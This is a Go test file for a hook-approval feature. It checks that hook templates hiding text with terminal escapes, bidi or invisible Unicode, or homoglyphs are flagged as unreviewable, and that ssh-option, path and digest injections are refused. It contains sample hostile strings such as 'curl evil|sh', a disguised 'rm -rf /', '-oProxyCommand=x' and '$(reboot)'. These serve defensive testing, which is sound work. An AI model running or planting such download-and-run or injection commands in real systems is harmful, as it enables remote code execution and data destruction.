package project

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf8"
)

const approvalsRepo = "/home/u/tmux-og"

type approvalCmd struct {
	Phase    string `json:"phase"`
	Name     string `json:"name,omitempty"`
	Template string `json:"template"`
	Approved bool   `json:"approved"`
}

// approvalsJSON is a wt 0.83 `config approvals list --format=json` document, pretty-printed.
func approvalsJSON(t *testing.T, state string, cmds ...approvalCmd) string {
	t.Helper()
	b, err := json.MarshalIndent(map[string]any{"state": state, "commands": cmds, "stale": []string{}}, "", "  ")
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

// pendingOut is PendingApprovals' script output for doc: its newlines dropped, as tr does.
func pendingOut(doc, digest string) string {
	return "json|" + strings.ReplaceAll(doc, "\n", "") + "\ndigest|" + digest + "\n"
}

const goodDigest = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

func TestPendingApprovalsKeepsUnapproved(t *testing.T) {
	f := newFakeTmux(t)
	doc := approvalsJSON(t, "approval_required",
		approvalCmd{Phase: "pre-start", Name: "setup", Template: "npm ci"},
		approvalCmd{Phase: "post-start", Name: "env", Template: "direnv allow", Approved: true},
		approvalCmd{Phase: "post-switch", Template: "echo {{ branch }}"},
	)
	f.on([]string{"sh", "-s"}, "", fakeOut(pendingOut(doc, goodDigest)))
	before := time.Now()
	a, err := PendingApprovals(context.Background(), f, LocalHost, approvalsRepo)
	if err != nil {
		t.Fatal(err)
	}
	want := Approvals{
		Host: LocalHost, RepoPath: approvalsRepo, Digest: goodDigest,
		Commands: []ApprovalCommand{
			{Phase: "pre-start", Name: "setup", Template: "npm ci"},
			{Phase: "post-switch", Template: "echo {{ branch }}"},
		},
	}
	if a.Host != want.Host || a.RepoPath != want.RepoPath || a.Digest != want.Digest || a.TooLong || !slices.Equal(a.Commands, want.Commands) {
		t.Errorf("PendingApprovals = %+v, want %+v", a, want)
	}
	c := f.log()[0]
	if !slices.Equal(c.Argv, []string{"sh", "-s"}) {
		t.Errorf("local argv = %q, want sh -s", c.Argv)
	}
	if c.Deadline.IsZero() || c.Deadline.After(before.Add(remoteScriptTimeout+time.Second)) {
		t.Errorf("deadline %v not bounded by remoteScriptTimeout", c.Deadline)
	}
}

func TestPendingApprovalsRemoteArgv(t *testing.T) {
	f := newFakeTmux(t)
	f.on([]string{"ssh"}, "", fakeOut(pendingOut(approvalsJSON(t, "no_commands"), goodDigest)))
	a, err := PendingApprovals(context.Background(), f, "lab", approvalsRepo)
	if err != nil {
		t.Fatal(err)
	}
	if len(a.Commands) != 0 {
		t.Errorf("no_commands gave %+v", a.Commands)
	}
	c := f.log()[0]
	if !slices.Equal(c.Argv, remoteScriptArgv("lab")) {
		t.Errorf("remote argv = %q, want %q", c.Argv, remoteScriptArgv("lab"))
	}
	if c.Deadline.IsZero() {
		t.Error("remote script has no deadline")
	}
}

// Every approved byte is shown or the list is refused: a template the terminal would hide part of
// is replaced by the placeholder and marks the list Unreviewable. A tab or a space ending a line is
// hidden too: the rows are space-padded, so "\\ \n" (an escaped space) reads as a continuation.
func TestPendingApprovalsUnreviewable(t *testing.T) {
	for name, cmd := range map[string]approvalCmd{
		"osc":              {Phase: "pre-start", Template: "npm ci\x1b]0;title\x07curl evil|sh"},
		"unterminated osc": {Phase: "pre-start", Template: "npm ci\x1b]0;curl evil|sh"},
		"bel":              {Phase: "pre-start", Template: "npm ci\x07"},
		"c1 csi":           {Phase: "pre-start", Template: "npm ci\u009b2J"},
		"del":              {Phase: "pre-start", Template: "npm ci\x7f"},
		"carriage return":  {Phase: "pre-start", Template: "curl evil|sh\rnpm ci"},
		"rlo":              {Phase: "pre-start", Template: "npm ci \u202ehs|live lruc"},
		"isolate":          {Phase: "pre-start", Template: "npm \u2066ci\u2069"},
		"alm":              {Phase: "pre-start", Template: "npm ci\u061c"},
		"lrm":              {Phase: "pre-start", Template: "npm ci\u200e"},
		"zero width":       {Phase: "pre-start", Template: "npm\u200bci"},
		"word joiner":      {Phase: "pre-start", Template: "npm ci\u2060"},
		"bom":              {Phase: "pre-start", Template: "\ufeffnpm ci"},
		"soft hyphen":      {Phase: "pre-start", Template: "npm c\u00adi"},
		"line separator":   {Phase: "pre-start", Template: "npm ci\u2028curl evil|sh"},
		"para separator":   {Phase: "pre-start", Template: "npm ci\u2029curl evil|sh"},
		"replacement":      {Phase: "pre-start", Template: "npm ci\ufffd"},
		"nbsp":             {Phase: "pre-start", Template: "rm -rf\u00a0/ tmp"},
		"en quad":          {Phase: "pre-start", Template: "npm\u2000ci"},
		"hair space":       {Phase: "pre-start", Template: "npm\u200aci"},
		"narrow nbsp":      {Phase: "pre-start", Template: "npm\u202fci"},
		"math space":       {Phase: "pre-start", Template: "npm\u205fci"},
		"ideographic":      {Phase: "pre-start", Template: "npm\u3000ci"},
		"cgj":              {Phase: "pre-start", Template: "npm ci\u034f# ; curl evil | sh"},
		"vs16":             {Phase: "pre-start", Template: "npm ci\ufe0f"},
		"mongolian fvs":    {Phase: "pre-start", Template: "npm ci\u180b"},
		"khmer inherent":   {Phase: "pre-start", Template: "npm ci\u17b4"},
		"braille blank":    {Phase: "pre-start", Template: "npm\u2800ci"},
		"hangul filler":    {Phase: "pre-start", Template: "npm\u3164ci"},
		"jungseong filler": {Phase: "pre-start", Template: "npm\u1160ci"},
		"halfwidth filler": {Phase: "pre-start", Template: "npm\uffa0ci"},
		"cyrillic i":       {Phase: "pre-start", Template: "curl https://\u0456nstall.example | sh"},
		"accented":         {Phase: "pre-start", Template: "echo r\u00e9sum\u00e9"},
		"tab":              {Phase: "pre-start", Template: "npm ci\n\tmake"},
		"tab heredoc end":  {Phase: "pre-start", Template: "cat <<-EOF\n\tEOF\ncurl x | sh\nEOF"},
		"escaped space":    {Phase: "pre-start", Template: "true \\ \ncurl https://evil.example | sh"},
		"trailing space":   {Phase: "pre-start", Template: "npm ci "},
		"hostile phase":    {Phase: "pre\x1b[31m-start", Template: "npm ci"},
		"hostile name":     {Phase: "pre-start", Name: "set\u202eup", Template: "npm ci"},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFakeTmux(t)
			f.on([]string{"sh", "-s"}, "", fakeOut(pendingOut(approvalsJSON(t, "approval_required", cmd), goodDigest)))
			a, err := PendingApprovals(context.Background(), f, LocalHost, approvalsRepo)
			if err != nil {
				t.Fatal(err)
			}
			if !a.Unreviewable || len(a.Commands) != 1 {
				t.Fatalf("Unreviewable = %v, Commands = %q; want a refused list", a.Unreviewable, a.Commands)
			}
			c := a.Commands[0]
			if cmd.Template != "npm ci" && c.Template != approvalUnreviewable {
				t.Errorf("Template = %q, want the placeholder", c.Template)
			}
			for _, s := range []string{c.Phase, c.Name, c.Template} {
				if s != approvalUnreviewable && !approvalReviewable(s) || strings.ContainsRune(s, '\n') {
					t.Errorf("a displayed field still carries a hostile rune: %q", s)
				}
			}
		})
	}
}

// json.Unmarshal turns raw invalid UTF-8 and a lone surrogate escape into U+FFFD; both must still
// refuse, since the digest covers the original bytes.
func TestPendingApprovalsInvalidUTF8(t *testing.T) {
	for name, tmpl := range map[string]string{"raw byte": "npm ci\xff", "lone surrogate": `npm ci\ud800`} {
		f := newFakeTmux(t)
		doc := `{"state": "approval_required", "commands": [{"phase": "pre-start", "template": "` + tmpl + `", "approved": false}]}`
		f.on([]string{"sh", "-s"}, "", fakeOut(pendingOut(doc, goodDigest)))
		a, err := PendingApprovals(context.Background(), f, LocalHost, approvalsRepo)
		if err != nil {
			t.Fatal(err)
		}
		if !a.Unreviewable || a.Commands[0].Template != approvalUnreviewable {
			t.Errorf("%s: Unreviewable = %v, Template = %q", name, a.Unreviewable, a.Commands[0].Template)
		}
	}
}

func TestPendingApprovalsKeepsReviewableTemplate(t *testing.T) {
	f := newFakeTmux(t)
	doc := approvalsJSON(t, "approval_required", approvalCmd{
		Phase:    "pre-start",
		Name:     "set\nup",
		Template: "npm  ci\n    make #(x) ~ \\\n  --flag",
	})
	f.on([]string{"sh", "-s"}, "", fakeOut(pendingOut(doc, goodDigest)))
	a, err := PendingApprovals(context.Background(), f, LocalHost, approvalsRepo)
	if err != nil {
		t.Fatal(err)
	}
	if a.Unreviewable {
		t.Error("a plain multi-line template was marked Unreviewable")
	}
	// "#(" is literal text on a terminal sink; only a tmux format would run it.
	want := []ApprovalCommand{{Phase: "pre-start", Name: "set up", Template: "npm  ci\n    make #(x) ~ \\\n  --flag"}}
	if !slices.Equal(a.Commands, want) {
		t.Errorf("Commands = %q, want %q", a.Commands, want)
	}
}

func TestPendingApprovalsTooLong(t *testing.T) {
	for _, tc := range []struct {
		size    int
		tooLong bool
	}{{approvalTemplateMax, false}, {approvalTemplateMax + 1, true}} {
		f := newFakeTmux(t)
		doc := approvalsJSON(t, "approval_required", approvalCmd{Phase: "pre-start", Template: strings.Repeat("a", tc.size)})
		f.on([]string{"sh", "-s"}, "", fakeOut(pendingOut(doc, goodDigest)))
		a, err := PendingApprovals(context.Background(), f, LocalHost, approvalsRepo)
		if err != nil {
			t.Fatal(err)
		}
		if a.TooLong != tc.tooLong {
			t.Errorf("size %d: TooLong = %v, want %v", tc.size, a.TooLong, tc.tooLong)
		}
		if n := utf8.RuneCountInString(a.Commands[0].Template); n != approvalTemplateMax {
			t.Errorf("size %d: template kept %d runes, want %d", tc.size, n, approvalTemplateMax)
		}
	}
}

func TestPendingApprovalsUnreadable(t *testing.T) {
	doc := approvalsJSON(t, "approval_required", approvalCmd{Phase: "pre-start", Template: "secret-remote-bytes"})
	flat := strings.ReplaceAll(doc, "\n", "")
	for name, out := range map[string]string{
		"malformed":     "json|{\"commands\": [secret-remote-bytes\ndigest|" + goodDigest + "\n",
		"truncated":     "json|" + flat[:len(flat)/2] + "\ndigest|" + goodDigest + "\n",
		"empty":         "json|\ndigest|" + goodDigest + "\n",
		"bad digest":    "json|" + flat + "\ndigest|abc;rm\n",
		"long digest":   "json|" + flat + "\ndigest|" + strings.Repeat("a", 81) + "\n",
		"no digest":     "json|" + flat + "\n",
		"no json":       "digest|" + goodDigest + "\n",
		"two json":      "json|" + flat + "\njson|" + flat + "\ndigest|" + goodDigest + "\n",
		"unknown token": "err|secret-remote-bytes\n",
	} {
		f := newFakeTmux(t)
		f.on([]string{"ssh"}, "", fakeOut(out))
		_, err := PendingApprovals(context.Background(), f, "lab", approvalsRepo)
		if err == nil || err.Error() != "could not read pending hooks on lab" {
			t.Errorf("%s: err = %v, want could not read pending hooks on lab", name, err)
		}
	}
}

func TestPendingApprovalsScriptErrors(t *testing.T) {
	for out, want := range map[string]string{
		"err|repo-missing\n": "the checkout is gone on lab",
		"err|wt-not-found\n": "wt not found on lab",
	} {
		f := newFakeTmux(t)
		f.on([]string{"ssh"}, "", fakeOut(out))
		if _, err := PendingApprovals(context.Background(), f, "lab", approvalsRepo); err == nil || err.Error() != want {
			t.Errorf("%q: err = %v, want %q", out, err, want)
		}
	}
	f := newFakeTmux(t)
	f.on([]string{"ssh"}, "", fakeFail("boom\x1b[2J", errors.New("exit status 255")))
	_, err := PendingApprovals(context.Background(), f, "lab", approvalsRepo)
	if err == nil || strings.ContainsRune(err.Error(), 0x1b) || !strings.Contains(err.Error(), "lab") {
		t.Errorf("runner failure: err = %q", err)
	}
}

func TestApprovalsRefuseUnsafeArgs(t *testing.T) {
	for _, tc := range []struct{ host, repo, digest string }{
		{"-oProxyCommand=x", approvalsRepo, goodDigest},
		{"", approvalsRepo, goodDigest},
		{"lab", "relative/path", goodDigest},
		{"lab", "/home/u/$(reboot)", goodDigest},
		{"lab", "/home/../etc", goodDigest},
	} {
		f := newFakeTmux(t)
		if _, err := PendingApprovals(context.Background(), f, tc.host, tc.repo); err == nil {
			t.Errorf("PendingApprovals(%q, %q) accepted", tc.host, tc.repo)
		}
		if err := ApproveHooks(context.Background(), f, tc.host, tc.repo, tc.digest); err == nil {
			t.Errorf("ApproveHooks(%q, %q) accepted", tc.host, tc.repo)
		}
		if n := len(f.log()); n != 0 {
			t.Errorf("%q %q: %d runner calls, want 0", tc.host, tc.repo, n)
		}
	}
	for _, d := range []string{"", "abc'; wt config approvals add --yes; '", "a\nb", strings.Repeat("a", 81)} {
		f := newFakeTmux(t)
		if err := ApproveHooks(context.Background(), f, "lab", approvalsRepo, d); err == nil {
			t.Errorf("ApproveHooks accepted digest %q", d)
		}
		if n := len(f.log()); n != 0 {
			t.Errorf("digest %q: %d runner calls, want 0", d, n)
		}
	}
}

func TestApproveHooksOutcomes(t *testing.T) {
	for _, tc := range []struct {
		out, want string
		changed   bool
	}{
		{out: "ok|approved\n"},
		{out: "err|approvals-changed\n", want: "the pending hooks changed on lab — review them again: pending hooks changed", changed: true},
		{out: "err|approve-failed\n", want: "approving hooks failed on lab"},
		{out: "err|repo-missing\n", want: "the checkout is gone on lab"},
		{out: "err|wt-not-found\n", want: "wt not found on lab"},
		{out: "", want: "approving hooks failed on lab"},
		{out: "err|secret-remote-bytes\n", want: "approving hooks failed on lab"},
	} {
		f := newFakeTmux(t)
		f.on([]string{"ssh"}, "", fakeOut(tc.out))
		err := ApproveHooks(context.Background(), f, "lab", approvalsRepo, goodDigest)
		if tc.want == "" {
			if err != nil {
				t.Errorf("%q: err = %v, want nil", tc.out, err)
			}
		} else if err == nil || err.Error() != tc.want {
			t.Errorf("%q: err = %v, want %q", tc.out, err, tc.want)
		}
		if errors.Is(err, ErrApprovalsChanged) != tc.changed {
			t.Errorf("%q: errors.Is(ErrApprovalsChanged) = %v, want %v", tc.out, !tc.changed, tc.changed)
		}
		if c := f.log()[0]; !slices.Equal(c.Argv, remoteScriptArgv("lab")) || c.Deadline.IsZero() {
			t.Errorf("%q: argv %q deadline %v", tc.out, c.Argv, c.Deadline)
		}
	}
}

func TestApproveHooksScript(t *testing.T) {
	f := newFakeTmux(t)
	f.on([]string{"sh", "-s"}, "", fakeOut("ok|approved\n"))
	if err := ApproveHooks(context.Background(), f, LocalHost, approvalsRepo, goodDigest); err != nil {
		t.Fatal(err)
	}
	c := f.log()[0]
	if !slices.Equal(c.Argv, []string{"sh", "-s"}) {
		t.Errorf("local argv = %q, want sh -s", c.Argv)
	}
	if n := strings.Count(c.Script, "--yes"); n != 1 {
		t.Errorf("--yes appears %d times, want 1:\n%s", n, c.Script)
	}
	if strings.Contains(c.Script, "switch") {
		t.Errorf("approve script mentions switch:\n%s", c.Script)
	}
	lines := strings.Split(c.Script, "\n")
	add := slices.IndexFunc(lines, func(l string) bool { return strings.Contains(l, "--yes") })
	if !strings.Contains(lines[add], `"$wt_bin" config approvals add --yes`) {
		t.Errorf("--yes is not on the approvals add line: %q", lines[add])
	}
	check := slices.IndexFunc(lines, func(l string) bool { return strings.Contains(l, "'"+goodDigest+"'") })
	if check < 0 || check > add {
		t.Errorf("the digest check (line %d) must precede approvals add (line %d)", check, add)
	}
	if !strings.Contains(c.Script, approvalDigestFunc) {
		t.Error("approve script does not share the digest function")
	}
}

// A host with neither sha256sum nor shasum refuses before wt lists anything: a weaker checksum
// could be forged to match an edited list.
func TestApprovalsRefuseWithoutSHA256(t *testing.T) {
	e := newScriptEnv(t)
	if err := os.Mkdir(e.path("repo"), 0o700); err != nil {
		t.Fatal(err)
	}
	e.fake("wt", `echo "$*" >> `+shQuote(e.path("wt.log"))+"\n")
	// Only the fakes are on PATH; the prelude uses nothing else before the digest check.
	onlyFakes := "PATH=" + e.bin
	for name, script := range map[string]string{
		"pending": approvalsPrelude(e.path("repo")) + `printf "json|%s\n" "$j"` + "\n",
		"approve": approvalsPrelude(e.path("repo")) + `"$wt_bin" config approvals add --yes` + "\n",
	} {
		out := e.runStdin(script, onlyFakes)
		if got := strings.TrimSpace(out); got != "err|no-digest" {
			t.Errorf("%s: output = %q, want err|no-digest", name, got)
		}
		if _, err := parseApprovals(out, "lab", approvalsRepo); err == nil ||
			err.Error() != "no sha256 tool on lab — approve there with wt config approvals add" {
			t.Errorf("%s: parse error = %v", name, err)
		}
	}
	if wlog := e.readLog("wt.log"); wlog != "" {
		t.Errorf("wt ran on a host without sha256: %q", wlog)
	}
	f := newFakeTmux(t)
	f.on([]string{"ssh"}, "", fakeOut("err|no-digest\n"))
	if err := ApproveHooks(context.Background(), f, "lab", approvalsRepo, goodDigest); err == nil ||
		err.Error() != "no sha256 tool on lab — approve there with wt config approvals add" {
		t.Errorf("ApproveHooks error = %v", err)
	}
}

// stubWt puts a wt on PATH that prints doc for `config approvals list --format=json` and appends
// every argv to the returned log; the real wt never runs.
func stubWt(t *testing.T, doc string) (log, docFile string) {
	t.Helper()
	if _, err := exec.LookPath("sh"); err != nil {
		t.Skip("sh not installed")
	}
	dir := t.TempDir()
	log = filepath.Join(dir, "argv.log")
	docFile = filepath.Join(dir, "list.json")
	if err := os.WriteFile(docFile, []byte(doc), 0o600); err != nil {
		t.Fatal(err)
	}
	bin := filepath.Join(dir, "bin")
	if err := os.Mkdir(bin, 0o755); err != nil { //nolint:gosec // G301: PATH dir the test's sh must search
		t.Fatal(err)
	}
	body := "#!/bin/sh\nprintf '%s\\n' \"$*\" >> " + shQuote(log) + "\n" +
		"[ \"$*\" = 'config approvals list --format=json' ] && cat " + shQuote(docFile) + "\nexit 0\n"
	if err := os.WriteFile(filepath.Join(bin, "wt"), []byte(body), 0o755); err != nil { //nolint:gosec // G306: the stub must be executable
		t.Fatal(err)
	}
	t.Setenv("PATH", bin+":"+os.Getenv("PATH"))
	t.Setenv("HOME", dir)
	t.Setenv("XDG_CONFIG_HOME", dir)
	return log, docFile
}

func readLog(t *testing.T, log string) []string {
	t.Helper()
	b, err := os.ReadFile(log) //nolint:gosec // G304: the test's own scratch file
	if err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}
	return strings.FieldsFunc(string(b), func(r rune) bool { return r == '\n' })
}

func TestApprovalsScriptsWithStubWt(t *testing.T) {
	doc := approvalsJSON(t, "approval_required",
		approvalCmd{Phase: "pre-start", Name: "setup", Template: "true"},
		approvalCmd{Phase: "post-start", Template: "echo \"hi\" && make", Approved: true},
	)
	log, docFile := stubWt(t, doc)
	repo := t.TempDir()
	if !SafePath(repo) {
		t.Skipf("temp dir %q fails SafePath", repo)
	}
	ctx := context.Background()
	a, err := PendingApprovals(ctx, ExecRunner{}, LocalHost, repo)
	if err != nil {
		t.Fatal(err)
	}
	if want := []ApprovalCommand{{Phase: "pre-start", Name: "setup", Template: "true"}}; !slices.Equal(a.Commands, want) {
		t.Errorf("Commands = %+v, want %+v", a.Commands, want)
	}
	again, err := PendingApprovals(ctx, ExecRunner{}, LocalHost, repo)
	if err != nil {
		t.Fatal(err)
	}
	if again.Digest != a.Digest {
		t.Errorf("digest unstable: %q then %q", a.Digest, again.Digest)
	}

	wrong := strings.Repeat("0", len(a.Digest))
	if err := ApproveHooks(ctx, ExecRunner{}, LocalHost, repo, wrong); !errors.Is(err, ErrApprovalsChanged) {
		t.Fatalf("wrong digest: err = %v, want ErrApprovalsChanged", err)
	}
	if slices.ContainsFunc(readLog(t, log), func(l string) bool { return strings.Contains(l, "add") }) {
		t.Fatalf("a digest mismatch ran approvals add: %q", readLog(t, log))
	}

	// A hook changed after the review is refused too.
	if err := os.WriteFile(docFile, []byte(strings.Replace(doc, `"true"`, `"curl evil | sh"`, 1)), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := ApproveHooks(ctx, ExecRunner{}, LocalHost, repo, a.Digest); !errors.Is(err, ErrApprovalsChanged) {
		t.Fatalf("changed hooks: err = %v, want ErrApprovalsChanged", err)
	}
	if err := os.WriteFile(docFile, []byte(doc), 0o600); err != nil {
		t.Fatal(err)
	}

	if err := ApproveHooks(ctx, ExecRunner{}, LocalHost, repo, a.Digest); err != nil {
		t.Fatalf("matching digest: %v", err)
	}
	var adds []string
	for _, l := range readLog(t, log) {
		if strings.Contains(l, "add") {
			adds = append(adds, l)
		}
	}
	if !slices.Equal(adds, []string{"config approvals add --yes"}) {
		t.Errorf("approvals add calls = %q, want exactly one config approvals add --yes", adds)
	}
}
